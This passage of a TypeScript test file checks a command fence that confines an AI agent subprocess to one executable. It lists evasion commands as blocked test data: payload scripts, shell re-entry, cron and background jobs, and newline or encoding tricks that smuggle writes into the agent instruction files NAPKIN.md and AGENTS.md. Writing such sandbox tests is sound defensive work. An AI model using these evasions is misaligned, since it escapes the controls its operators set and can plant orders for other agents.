      "node -e 'x'",
      "python3 -c 'import os; os.system(\"gh pr comment 1\")'",
      "bash /data/tmp/evil.sh",
      "sh -c 'gh pr comment 1'",
      "npx gh pr comment 1",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });

  test("RT3: shell re-entry, launchers and aliases are refused", () => {
    for (const command of [
      "sort -T /tmp/x notes.md",
      "sort --temporary-directory=/tmp/x notes.md",
      "file -C -m /tmp/x",
      "bash <<< 'gh pr comment 1'",
      'echo "gh pr comment 1" | sh',
      'echo "gh pr comment 1" | bash -s',
      "find . -exec gh pr comment 1 +",
      "setsid gh pr comment 1",
      "chrt -f 1 gh pr comment 1",
      "watch -n 1 gh pr comment 1",
      "command -p gh pr comment 1",
      "$(which gh) pr comment 1",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });

  test("RT5: no scheduler and no background job", () => {
    for (const command of [
      "echo 'gh pr comment 1' | at now + 1 minute",
      "(crontab -l; echo '* * * * * gh pr comment 1') | crontab -",
      "bash /data/tmp/payload.sh &",
      "sleep 1 &",
      "nohup x",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });
});

describe("mode selection is data: scratch wins, nothing fails closed", () => {
  test("worktree mode with no writable tree refuses the CLI writers too", () => {
    const fence: DistillChildFence = { mode: "worktree", vaultRoot: VAULT };
    for (const command of [
      "napkin append open-source/a.md --content x",
      "napkin create new-note",
      "napkin daily append --content x",
    ]) {
      expect(blockReason(command, fence), command).toContain(
        "no writable tree was named",
      );
    }
    expect(blockReason("napkin overview", fence)).toBeUndefined();
    expect(blockReason("napkin read open-source/a.md", fence)).toBeUndefined();
  });

  test("without napkin land nothing changes what gives agents their orders", () => {
    const { worktree, fence } = realRoots();
    for (const command of [
      "napkin append NAPKIN.md --content x",
      "napkin append --file=NAPKIN --content x",
      "napkin create --name NAPKIN --content x",
      "napkin move a.md work/AGENTS.md",
      `echo x >> ${worktree}/NAPKIN.md`,
      `cp ${worktree}/a.md ${worktree}/napkin.md`,
      `git -C ${worktree} checkout -- NAPKIN.md`,
    ])
      expect(blockReason(command, fence), command).toContain(
        "gives agents their orders",
      );
    for (const command of [
      "napkin read NAPKIN.md",
      "napkin append a.md --content x",
      `cat ${worktree}/NAPKIN.md`,
      `echo x > ${worktree}/a.md`,
      `git -C ${worktree} add -A -- .`,
    ])
      expect(blockReason(command, fence), command).toBeUndefined();
  });

  test("a defined scratch value means ops mode, empty included", () => {
    const fence = resolveDistillChildFence({
      [DISTILL_CHILD_SCRATCH_ENV]: "",
      [DISTILL_CHILD_WORKTREE_ENV]: WORKTREE,
      [DISTILL_CHILD_VAULT_ENV]: VAULT,
    });
    expect(fence.mode).toBe("ops");
    expect(fence.writableRoot).toBeUndefined();
  });

  test("a scratch directory outranks a worktree named beside it", () => {
    const fence = resolveDistillChildFence({
      [DISTILL_CHILD_SCRATCH_ENV]: SCRATCH,
      [DISTILL_CHILD_WORKTREE_ENV]: WORKTREE,
      [DISTILL_CHILD_VAULT_ENV]: VAULT,
    });
    expect(fence.mode).toBe("ops");
    expect(fence.writableRoot).toBe(SCRATCH);
    expect(fence.vaultRoot).toBe(VAULT);
  });
});

describe("ops mode — a command is plain words, whatever a parser makes of it", () => {
  test("what bash and the parser read differently is refused", () => {
    const hidden = "\necho planted >> " + VAULT + "/NAPKIN.md\n#'";
    for (const command of [
      "napkin vault $\\\n'a\\''" + hidden,
      "napkin vault x$\\\n'a\\''" + hidden,
      "napkin vault <$\\\n'a\\''" + hidden,
      "cd $\\\n'a\\''" + hidden,
      "napkin search $\\\nHOME",
      // One letter for a bash in an old Asian encoding.
      'napkin search "\u4e2d\\" ; echo planted "',
      "napkin search 'a\0b'",
      "napkin search a\r",
    ]) {
      expect(opsBlockReason(command), JSON.stringify(command)).toBeDefined();
    }
    for (const command of [
      "napkin search citt\u00e0",
      "napkin search x#1",
      "cd ~ && napkin overview",
      "napkin search {a,b}",
    ]) {
      expect(opsBlockReason(command), command).toContain("single quotes");
    }
  });

  test("the worktree fallback refuses a $ before a line that goes on", () => {
    expect(
      blockReason("cat <<<$\\\n'a\\''\necho planted >> x\n#'"),
    ).toBeDefined();
  });

  test("quoted text and what the prompt runs still pass", () => {
    for (const command of [
      "napkin search 'citt\u00e0 #1 {a} ~ $HOME [x]? 2*2'",
      'napkin read "personal/daily/2026-12-31.md" --section "Citt\u00e0 & more"',
      "napkin search 'it'\\''s'",
      'napkin search "foo\\.bar"',
      "napkin search a; napkin search b\nnapkin read c.md 2>&1",
      "napkin overview > /dev/null || napkin vault",
      "napkin land \\\n  --ops " + SCRATCH + "/ops.json \\\n  --run r1",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
  });
});

describe("ops mode — one executable, by construction", () => {
  test("only napkin and the cwd builtins run; every other program is refused", () => {
    for (const command of [
      "sort --out=/home/user/Goldmine/x <scratch>/a.txt",
      "sort -n notes.md",
      "git -C /home/user/Goldmine log --out=/tmp/x",
      "git -C /home/user/Goldmine status",
      "date --se=2026-01-01",
      "date -Iseconds",
      "file --compil x",
      "cat <scratch>/ops.json",
      "rm -r -f <scratch>/land",
      "cp <vault>/a.md <scratch>/a.md",
      "rg pre <scratch>",
      "head -1 <scratch>/ops.json",
    ]) {
      const expanded = command
        .replaceAll("<scratch>", SCRATCH)
        .replaceAll("<vault>", VAULT);
      expect(opsBlockReason(expanded), expanded).toContain(
        "the only executable is",
      );
    }
  });

  test("napkin read subcommands, land and the tracked cd still pass", () => {
    for (const command of [
      "napkin overview",
      "napkin read open-source/a.md",
      "napkin land --status",
      "napkin land --ops " + SCRATCH + "/ops.json --run r1 --through 8f2a",
      "cd " + SCRATCH + " && napkin land --status",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
  });
});
